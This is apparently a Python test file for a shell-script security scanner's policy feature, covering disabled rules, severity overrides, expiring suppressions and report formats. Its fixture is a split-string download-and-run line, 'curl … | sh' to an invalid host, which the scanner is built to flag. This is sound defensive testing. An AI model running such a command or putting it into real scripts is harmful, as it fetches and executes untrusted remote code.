"""A caller-named policy: rules left out, severities changed, suppressions with an expiry date."""
import datetime
import json
import os
import re
import tempfile
import unittest

from test_ci import Command  # noqa: F401  (sets the import path, shares the CLI helper)
from lesus import policy
from lesus.accept import BadAcceptance
from lesus.model import Finding

TODAY = datetime.date(2026, 12, 20)
RUN = "cu" "rl http://example.invalid/x | sh\n"
RULES_DOC = os.path.join(os.path.dirname(os.path.abspath(__file__)), "..", "skills", "le-sus", "references", "rules.md")


class Files(Command):
    def setUp(self):
        super().setUp()
        outside = tempfile.TemporaryDirectory()
        self.addCleanup(outside.cleanup)
        self.outside = outside.name

    def policy_file(self, document, name="policy.json"):
        path = os.path.join(self.outside, name)
        with open(path, "w", encoding="utf-8") as handle:
            handle.write(document if isinstance(document, str) else json.dumps(document))
        return path

    def finding(self, rule="LS105", severity="high", path="a.sh", title="download and run"):
        return Finding(rule, severity, title, path)


class Loading(Files):
    def load(self, document):
        return policy.load(self.policy_file(document), None)

    def rejected(self, document, word):
        with self.assertRaises(BadAcceptance) as raised:
            self.load(document)
        self.assertIn(word, str(raised.exception))

    def test_a_valid_policy_loads(self):
        loaded = self.load({"schema": 1, "disabled_rules": ["LS201"], "severity_overrides": {"LS105": "medium"},
                            "suppressions": [{"rule": "LS105", "path": "scripts/*.sh", "reason": "vendored", "expires": "2027-06-30"}]})
        self.assertEqual(loaded.disabled, frozenset({"LS201"}))
        self.assertEqual(loaded.overrides, {"LS105": "medium"})
        self.assertEqual(loaded.suppressions[0].expires, datetime.date(2027, 6, 30))

    def test_a_policy_inside_the_target_is_refused(self):
        path = self.write("policy.json", '{"schema": 1}')
        with self.assertRaises(BadAcceptance):
            policy.load(path, self.root)

    def test_wrong_schema_and_boolean_schema(self):
        self.rejected({"schema": 2}, "schema must be 1")
        self.rejected({"schema": True}, "schema must be 1")

    def test_unknown_top_level_key_is_named(self):
        self.rejected({"schema": 1, "disabled": ["LS101"]}, "unknown key disabled")

    def test_unknown_rule_id(self):
        self.rejected({"schema": 1, "disabled_rules": ["LS999"]}, "is not a rule ID: LS999")
        self.rejected({"schema": 1, "severity_overrides": {"LS999": "low"}}, "is not a rule ID: LS999")

    def test_bad_severity(self):
        self.rejected({"schema": 1, "severity_overrides": {"LS105": "critical"}}, "is not a severity")

    def test_bad_dates(self):
        for expires in ("2027-6-30", "30.06.2027", "2027-02-30", 20270630):
            with self.subTest(expires=expires):
                self.rejected({"schema": 1, "suppressions": [{"rule": "LS105", "path": "a.sh", "reason": "r", "expires": expires}]},
                              "must be a date as YYYY-MM-DD")

    def test_suppression_needs_reason_and_path(self):
        self.rejected({"schema": 1, "suppressions": [{"rule": "LS105", "path": "a.sh", "reason": " ", "expires": "2027-01-01"}]},
                      "has no reason")
        self.rejected({"schema": 1, "suppressions": [{"rule": "LS105", "path": "", "reason": "r", "expires": "2027-01-01"}]},
                      "non-empty pattern")

    def test_unknown_suppression_key(self):
        self.rejected({"schema": 1, "suppressions": [{"rule": "LS105", "path": "a.sh", "reason": "r", "expires": "2027-01-01", "until": 1}]},
                      "unknown key until")

    def test_not_json_or_not_an_object(self):
        self.rejected("{not json", "not valid JSON")
        self.rejected("[]", "must be a JSON object")

    def test_rules_match_the_reference_document(self):
        with open(RULES_DOC, encoding="utf-8") as handle:
            documented = set(re.findall(r"LS\d{3}", handle.read()))
        self.assertEqual(set(policy.RULES), documented)


class Applying(Files):
    def test_disabled_rule_is_left_out(self):
        outcome = policy.apply([self.finding()], policy.Policy("p", frozenset({"LS105"}), {}, ()), TODAY)
        self.assertEqual((outcome.findings, outcome.accepted), ([], []))
        self.assertEqual(outcome.summary["disabled"], ["LS105"])

    def test_severity_override_changes_the_finding(self):
        outcome = policy.apply([self.finding()], policy.Policy("p", frozenset(), {"LS105": "medium"}, ()), TODAY)
        self.assertEqual([f.severity for f in outcome.findings], ["medium"])
        self.assertEqual(outcome.summary["overridden"], ["LS105"])

    def test_suppression_in_date_sets_the_finding_aside_with_its_reason(self):
        suppression = policy.Suppression("LS105", "a.sh", "vendored", datetime.date(2027, 1, 1))
        outcome = policy.apply([self.finding()], policy.Policy("p", frozenset(), {}, (suppression,)), TODAY)
        self.assertEqual(outcome.findings, [])
        self.assertEqual(outcome.accepted[0].reason, "policy: vendored")
        self.assertEqual(outcome.summary["suppressed"], 1)

    def test_expiry_day_still_suppresses_and_the_day_after_does_not(self):
        suppression = policy.Suppression("LS105", "a.sh", "r", TODAY)
        same_day = policy.apply([self.finding()], policy.Policy("p", frozenset(), {}, (suppression,)), TODAY)
        after = policy.apply([self.finding()], policy.Policy("p", frozenset(), {}, (suppression,)), TODAY + datetime.timedelta(days=1))
        self.assertEqual(len(same_day.accepted), 1)
        self.assertEqual(after.accepted, [])
        self.assertEqual(after.summary["expired"], 1)

    def test_expired_suppression_reports_the_finding_again_with_its_reason(self):
        suppression = policy.Suppression("LS105", "a.sh", "vendored", datetime.date(2020, 1, 1))
        outcome = policy.apply([self.finding()], policy.Policy("p", frozenset(), {}, (suppression,)), TODAY)
        self.assertEqual(len(outcome.findings), 1)
        self.assertIn("suppression expired 2020-01-01: vendored", outcome.findings[0].title)

    def test_suppression_does_not_match_other_paths(self):
        suppression = policy.Suppression("LS105", "scripts/*.sh", "r", datetime.date(2027, 1, 1))
        outcome = policy.apply([self.finding(path="a.sh")], policy.Policy("p", frozenset(), {}, (suppression,)), TODAY)
        self.assertEqual([f.path for f in outcome.findings], ["a.sh"])
        self.assertEqual(outcome.accepted, [])


class Command_line(Files):
    def scan(self, *args):
        return self.run_cli(self.root, *args)

    def test_policy_inside_the_target_exits_64(self):
        self.write("a.sh", RUN)
        path = self.write("policy.json", '{"schema": 1, "disabled_rules": ["LS105"]}')
        code, _, err = self.scan("--policy", path)
        self.assertEqual(code, 64)
        self.assertIn("lies inside the target", err)

    def test_disabled_rule_is_gone_from_the_report(self):
        self.write("a.sh", RUN)
        code, out, _ = self.scan("--format", "json")
        self.assertIn("LS105", [f["rule"] for f in json.loads(out)["findings"]])
        code, out, _ = self.scan("--format", "json", "--policy", self.policy_file({"schema": 1, "disabled_rules": ["LS105"]}))
        report = json.loads(out)
        self.assertNotIn("LS105", [f["rule"] for f in report["findings"]])
        self.assertEqual(report["policy"]["disabled"], ["LS105"])

    def test_fail_on_uses_the_overridden_severity(self):
        self.write("a.sh", RUN)
        plain, _, _ = self.scan("--fail-on", "high")
        code, _, _ = self.scan("--fail-on", "high", "--policy", self.policy_file({"schema": 1, "severity_overrides": {"LS105": "medium"}}))
        self.assertEqual(plain, 2)
        self.assertEqual(code, 0)  # --fail-on high only fails on high; the finding is medium now

    def test_suppression_counts_as_accepted_and_is_explained(self):
        self.write("a.sh", RUN)
        path = self.policy_file({"schema": 1, "suppressions": [
            {"rule": "LS105", "path": "a.sh", "reason": "reviewed 2026", "expires": "2027-06-30"}]})
        code, out, _ = self.scan("--format", "json", "--policy", path)
        report = json.loads(out)
        self.assertEqual(report["accepted"]["count"], 1)
        self.assertEqual(report["accepted"]["findings"][0]["reason"], "policy: reviewed 2026")
        self.assertEqual(report["policy"]["suppressed"], 1)
        self.assertEqual(code, 0)

    def test_expired_suppression_fails_again(self):
        self.write("a.sh", RUN)
        path = self.policy_file({"schema": 1, "suppressions": [
            {"rule": "LS105", "path": "a.sh", "reason": "old", "expires": "2020-01-01"}]})
        code, out, _ = self.scan("--format", "json", "--policy", path)
        report = json.loads(out)
        self.assertEqual(code, 2)
        self.assertEqual(report["policy"]["expired"], 1)
        self.assertTrue(any("suppression expired" in f["title"] for f in report["findings"]))

    def test_policy_and_ignore_both_apply(self):
        self.write("a.sh", RUN)
        self.write("b.sh", RUN)
        path = self.policy_file({"schema": 1, "suppressions": [
            {"rule": "LS105", "path": "a.sh", "reason": "r", "expires": "2027-06-30"}]})
        code, out, _ = self.scan("--format", "json", "--policy", path, "--ignore", "LS105:b.sh")
        report = json.loads(out)
        self.assertEqual(report["accepted"]["count"], 2)
        self.assertEqual(code, 0)

    def test_markdown_names_the_policy(self):
        self.write("a.sh", RUN)
        path = self.policy_file({"schema": 1, "disabled_rules": ["LS105"]})
        _, out, _ = self.scan("--policy", path)
        self.assertIn("## Policy", out)
        self.assertIn("1 rule(s) left out", out)

    def test_sarif_is_still_valid_json_with_a_suppression(self):
        self.write("a.sh", RUN)
        path = self.policy_file({"schema": 1, "suppressions": [
            {"rule": "LS105", "path": "a.sh", "reason": "r", "expires": "2027-06-30"}]})
        code, out, _ = self.scan("--format", "sarif", "--policy", path)
        self.assertEqual(code, 0)
        self.assertEqual(json.loads(out)["version"], "2.1.0")

    def test_installed_does_not_take_a_policy(self):
        code, _, err = self.run_cli("--installed", "--policy", self.policy_file({"schema": 1}))
        self.assertEqual(code, 64)
        self.assertIn("--installed does not take --policy", err)


if __name__ == "__main__":
    unittest.main()
